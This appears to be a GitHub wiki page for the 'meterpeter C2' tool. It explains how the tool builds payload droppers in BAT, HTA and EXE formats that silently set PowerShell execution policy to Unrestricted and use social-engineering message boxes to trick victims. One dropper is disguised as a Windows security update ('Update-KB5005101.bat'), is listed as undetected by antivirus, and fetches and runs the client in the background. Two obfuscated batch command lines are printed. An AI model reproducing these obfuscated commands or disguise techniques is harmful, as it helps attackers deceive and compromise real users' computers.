<br />

## :octocat: Description
**[`meterpeter C2`](https://github.com/r00t-3xp10it/meterpeter)** auto-creates client (payload) <b><i>dropper(s)</i></b> in three diferent file formats (` BAT | HTA | EXE `), all of the droppers are capable of auto-change-PS-ExecutionPolicy to 'Unrestricted' to be abble to silent run PS1 scripts, all droppers will also spawn a messagebox (dialogbox) or any type of Social Engineering technic to better trick target user into executing our payload.
<br /><br />


## :octocat: Remark<br />
- **`$env:TMP:`** its the client (payload) default Working Directory (remote)<br />
- Its advice to **[`migrate`](https://github.com/r00t-3xp10it/meterpeter/wiki/meterpeter---client-standalone-executable#meterpeter---migrate-from-clientexe-to-a-stable-connection)** from **`Client.exe`** process as soon as possible, to prevent Client.exe possible malfunctions.<br /><br />

<br />

|Id|Dropper file name|Format|AV Detection|Execution|
|---|---|---|---|---|
|1|Update-KB5005101.bat|BAT|Undetected|PS ExecutionPolicy bypass + Social Engineering command<br />spawn a mimimized cmd prompt for a few seconds while downloading\executing the client in a background process|


### Dropper.bat faster execution:<br />
Manual edit [Update-KB5005101.bat](https://github.com/r00t-3xp10it/meterpeter/blob/master/mimiRatz/Update-KB5005101) and delete the follow lines before running meterpeter C2 server ..

- 1 - The line 3 displays terminal windows **TITLE** and security updates installed **(Get-Hotfix)**
  - Get-hotfix will take aprox 2-3 seconds to present the security updates list 
```
,Col%ls%or 0E && (,(@tIt%&1%lE ^Cumu%_UUID_%l^ati%#1%v^e Sec%#1%u^ri%_i_%ty Up^dat%'%e KB%Buffer_%4524147 && @Pow%#1%E^rsH^el%Socket():%l Ge^t-Hot%vibes%Fi^x),)
```
- 2 - The Line 4 sets powershell execution policy to **UnRestricted**
  - Setting target powershell execution policy will take aprox 1-2 seconds to execute  
```
@cm%Buff#1%d ^/R Ec^h%i0%O A|Pow^er%_GUID_%sh^elL Set-Exec^UtI%'B%onPo^lI%send(i)%cY Unr%db%e^stric^t%OFF%ed -Sc%_i0%o^pe Cur%_%r^ent%LANG%Us^er
```
<H2>REMARK: "If those 2 lines are deleted, then the bat execution will be faster"..</H2><br />


If you wish to supress dropper msgboxs then edit [update.ps1](https://github.com/r00t-3xp10it/meterpeter/blob/master/mimiRatz/update.ps1) and change:
![rot13](https://user-images.githubusercontent.com/23490060/136720890-102177e0-a02d-492d-be60-08bf6aadac0e.png)

<br />

## :octocat: Article Quick Jump List<br />
- [meterpeter - Manually Compile Client](https://github.com/r00t-3xp10it/meterpeter/wiki/meterpeter---client-standalone-executable#ps2exe---manually-compile-client)<br />
- [meterpeter - The Auto-Compile Function](https://github.com/r00t-3xp10it/meterpeter/wiki/meterpeter---client-standalone-executable#meterpeter---the-auto-compile-function)<br />
- [meterpeter - Migrate to a stable connection](https://github.com/r00t-3xp10it/meterpeter/wiki/meterpeter---client-standalone-executable#meterpeter---migrate-from-clientexe-to-a-stable-connection)<br />
- [meterpeter - Delete remote Task](https://github.com/r00t-3xp10it/meterpeter/wiki/meterpeter---client-standalone-executable#meterpeter---delete-remote-task)<br /><br />

---